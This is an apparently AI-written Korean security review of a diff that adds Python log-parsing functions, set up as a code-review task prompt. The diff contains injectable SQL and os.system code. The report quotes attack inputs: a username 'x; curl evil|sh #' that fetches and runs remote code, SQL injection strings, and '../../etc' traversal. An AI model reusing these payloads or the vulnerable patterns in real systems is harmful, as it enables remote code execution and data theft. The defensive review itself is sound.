# 스킬 적용 (skills/security-audit/SKILL.md)

과제: 당신은 팀 코드 리뷰어다. 코딩 에이전트가 만든 아래 변경(브랜치 vs main)을 푸시 전에 보안 관점으로 검증하고, 리뷰어가 읽을 근거를 남겨라. 요구사항: '로그인 실패가 5회 이상인 사용자를 반환, 사용자 조회와 리포트 내보내기 추가'. 실제로 코드를 실행할 수는 없고 읽기만 가능하다고 가정한다.

```diff
+++ b/logparse/auth.py
+import json, os
+def load_events(path):
+    events = []
+    for line in open(path):
+        events.append(json.loads(line))
+    return events
+
+def failed_logins(events, threshold=5):
+    counts = {}
+    for e in events:
+        if e["status"] == "failed":
+            counts[e["user"]] = counts.get(e["user"], 0) + 1
+    return [u for u, c in counts.items() if c > threshold]
+
+def lookup_user(conn, name):
+    return conn.execute(f"SELECT * FROM users WHERE name = '{name}'")
+
+def export_report(user, outdir):
+    os.system("tar czf " + outdir + "/" + user + ".tgz /var/log/app/" + user)
+++ b/tests/test_auth.py
+def test_failed_logins():
+    ev = [{"user":"a","status":"failed"}]*7 + [{"user":"b","status":"failed"}]*2
+    assert failed_logins(ev) == ["a"]
```
출력: 감사 보고서(발견 목록: 위치, 공격 경로, 영향, 수정안, 확신도)와 코드를 실행하지 않아 확인 못 한 한계.

# 보안 리뷰 보고서: `logparse/auth.py` 변경 (브랜치 vs main)

**판정: 푸시 차단 권고.** 치명·높음 2건(SQL 인젝션, OS 명령 주입)이 있고 둘 다 수정이 간단합니다.
**방법:** 정적 읽기만 했습니다. diff 안에서 신뢰 경계를 넘는 입력(로그 파일 내용, `name`, `user`, `outdir`)이 어떤 싱크에 닿는지 추적했습니다. 코드는 실행하지 않았습니다.

## 발견 목록

| # | 심각도 | 위치 | 제목 | 확신도 |
|---|---|---|---|---|
| 1 | 치명 | `export_report` | OS 명령 주입 (`os.system` + 문자열 연결) | 싱크: 높음 / 도달성: 중간 |
| 2 | 높음 | `lookup_user` | SQL 인젝션 (f-string 쿼리) | 높음 |
| 3 | 중간 | `export_report` | 경로 순회 (`user`, `outdir`) | 높음 |
| 4 | 중간 | `failed_logins` | 요구사항과 불일치: `>` 대신 `>=`가 맞음 (탐지 누락) | 높음 |
| 5 | 낮음~중간 | `load_events` / `failed_logins` | 비정형 로그 입력에 대한 견고성 부족, 가용성 | 높음 |
| 6 | 낮음 | `lookup_user` | `SELECT *`로 민감 컬럼 과다 노출 가능, 커서 반환 | 중간 |
| 7 | 낮음 | `failed_logins` | 사용자명 정규화 없음 (대소문자·공백 변형으로 집계 분산) | 중간 |

### 1. OS 명령 주입 (치명)
- **위치:** `export_report`의 `os.system("tar czf " + outdir + "/" + user + ".tgz /var/log/app/" + user)`
- **공격 경로:** `user`는 `failed_logins()`가 로그의 `e["user"]`에서 가져온 값이고, 이는 로그인 시도 때 공격자가 입력한 사용자명입니다. 공격자가 `x; curl evil|sh #` 같은 이름으로 로그인을 6회 이상 실패시킵니다. 이 이름이 임계값을 넘어 리포트 대상이 되면 `os.system`이 `/bin/sh`로 실행합니다. 2차(저장형) 주입이라 공격자가 리포트 실행자와 직접 접촉하지 않아도 됩니다. `outdir`도 같은 방식으로 주입됩니다.
- **영향:** 리포트를 생성하는 계정 권한으로 임의 명령을 실행합니다. 로그를 읽는 권한이 있으므로 서버 장악과 로그 변조로 이어질 수 있습니다.
- **수정안:**
  ```python
  import re, subprocess
  from pathlib import Path
  BASE = Path("/var/log/app").resolve()
  USER_RE = re.compile(r"[A-Za-z0-9._@-]{1,64}")

  def export_report(user, outdir):
      if not USER_RE.fullmatch(user) or user in (".", ".."):
          raise ValueError("invalid user")
      src = (BASE / user).resolve()
      if BASE not in src.parents:
          raise ValueError("path escape")
      out = Path(outdir).resolve()          # 허용된 출력 루트 아래인지도 검증
      subprocess.run(["tar", "czf", str(out / f"{user}.tgz"), "-C", str(BASE), "--", user],
                     check=True, shell=False)
  ```
  `os.system`은 쓰지 않습니다. 인자는 리스트로 넘깁니다. 사용자명은 허용 목록(allowlist)으로 검증합니다.
- **확신도:** 싱크 자체는 높습니다. 실제 도달성은 `export_report`를 호출하는 코드가 diff에 없어서 중간입니다. 다만 요구사항이 "5회 이상 실패 사용자 → 리포트 내보내기"라서 위 경로가 의도된 사용 흐름입니다.

### 2. SQL 인젝션 (높음)
- **위치:** `lookup_user`의 `f"SELECT * FROM users WHERE name = '{name}'"`
- **공격 경로:** `name`에 `' OR '1'='1` 또는 `' UNION SELECT ...`를 넣습니다. `name`이 로그에서 온 값(실패한 로그인 사용자명)이면 1번과 같은 방식으로 공격자가 제어합니다.
- **영향:** 사용자 테이블 전체 유출(해시, 이메일 등)과 데이터 조작입니다. sqlite3 `execute`는 다중 구문을 막지만 UNION과 불리언 기반 추출은 가능합니다.
- **수정안:**
  ```python
  def lookup_user(conn, name):
      return conn.execute("SELECT id, name FROM users WHERE name = ?", (name,)).fetchall()
  ```
  placeholder는 드라이버에 맞게 `?` 또는 `%s`를 씁니다.
- **확신도:** 높음. 문자열 보간이 그대로 보입니다.

### 3. 경로 순회 (중간)
- **위치:** `export_report`의 `user`, `outdir`
- **공격 경로:** `user=../../etc`이면 `/var/log/app/../../etc`가 아카이브되어 로그 디렉터리 밖 데이터가 유출됩니다. `/`가 들어간 `user`로 `outdir` 밖에 파일이 쓰이고, 호출자가 `outdir`을 통제하면 임의 위치에 쓸 수 있습니다.
- **영향:** 임의 디렉터리 읽기(아카이브 경유)와 임의 위치 쓰기입니다.
- **수정안:** 1번의 허용 목록 검증과 `resolve()` 후 베이스 디렉터리 포함 검사를 적용합니다. `outdir`는 고정된 출력 루트 아래만 허용합니다.
- **확신도:** 높음.

### 4. 임계값 off-by-one (중간, 보안 기능 결함)
- **위치:** `failed_logins`의 `c > threshold`
- **내용:** 요구사항은 "5회 **이상**"인데 구현은 정확히 5회 실패한 사용자를 제외합니다. 무차별 대입 탐지가 한 번 늦게 발동합니다. 테스트(7회/2회)는 경계값을 확인하지 않아 이를 잡지 못합니다.
- **수정안:** `c >= threshold`로 바꾸고, 정확히 4회, 5회, 6회인 경계 테스트를 추가합니다.
- **확신도:** 높음. 요구사항 문구와 코드를 대조한 결과입니다.

### 5. 입력 견고성과 가용성 (낮음~중간)
- **위치:** `load_events`, `failed_logins`
- **내용:**
  - `open()`을 닫지 않습니다(`with` 미사용).
  - 손상된 줄 하나에서 `json.JSONDecodeError`가 나면 전체 처리가 중단됩니다. 로그 일부를 오염시킬 수 있는 공격자가 분석 자체를 막을 수 있습니다.
  - 키가 없으면 `KeyError`가 납니다. `user`가 리스트나 딕셔너리면 `counts` 키로 쓸 때 `TypeError`가 납니다.
  - 전체를 메모리에 적재하므로 큰 로그에서 메모리가 고갈될 수 있습니다.
- **수정안:** `with open(..., encoding="utf-8")`와 제너레이터 스트리밍을 쓰고, 줄 단위 `try/except`로 불량 줄을 건너뛰며 카운트합니다. `e.get("status")`, `isinstance(user, str)` 검사도 추가합니다.
- **확신도:** 높음.

### 6. 과다 조회 (낮음)
- `SELECT *`는 비밀번호 해시나 토큰 컬럼까지 반환할 수 있습니다. 필요한 컬럼만 지정합니다.
- 함수가 행이 아닌 커서를 반환해 호출자가 쓰는 방식이 불분명합니다.
- 이 함수를 호출하는 곳에 인가 검사가 있는지는 diff에서 확인되지 않습니다.
- **확신도:** 중간.

### 7. 사용자명 정규화 (낮음)
`Admin`, `admin`, `admin `이 서로 다른 키로 집계되어 임계값 회피가 가능합니다. 로그인 시스템의 정규화 규칙에 맞춰 집계 전에 정규화합니다.
**확신도:** 중간.

## 테스트 관련
현재 테스트는 정상 경로 1개뿐입니다. 다음 테스트를 추가해야 합니다.
- 임계값 경계(4, 5, 6회)
- `user`에 `; id`, `../`, 공백, 선행 `-`가 들어간 경우 `export_report`가 거부하는지
- `lookup_user("' OR '1'='1")`이 행 0개를 반환하는지
- 손상된 JSON 줄이 있는 입력

## 확인하지 못한 한계 (코드 미실행, diff만 열람)
- 취약점을 재현하지 못했습니다. 위 내용은 모두 소스 읽기 기반의 정적 판단이며 "재현 확인" 상태가 아닙니다.
- 호출자와 입력 출처가 diff에 없습니다. `name`, `user`, `outdir`이 외부에서 오는지, 어떤 권한으로 실행되는지는 가정입니다. 1번의 도달성이 "중간"인 이유입니다.
- DB 드라이버와 스키마를 모릅니다. 다중 구문 허용 여부, placeholder 형식, 민감 컬럼 유무는 미확인입니다.
- 인증과 인가 계층, 실행 환경(권한, 컨테이너, 셸 종류), 로그 파일의 쓰기 권한은 범위 밖입니다.
- 의존성과 기존 코드(main에 이미 있던 결함)는 검토하지 않았습니다. 이 변경이 새로 들여온 결함만 봤습니다.
- 수정안 코드는 구문과 동작을 실행해 검증하지 않았습니다. 적용 후 위 테스트로 확인하세요.

## 요약
1번과 2번은 푸시 전에 반드시 수정합니다. 3번은 1번 수정과 함께 처리됩니다. 4번과 5번은 같은 PR에서 고치고 경계 테스트를 추가하길 권합니다.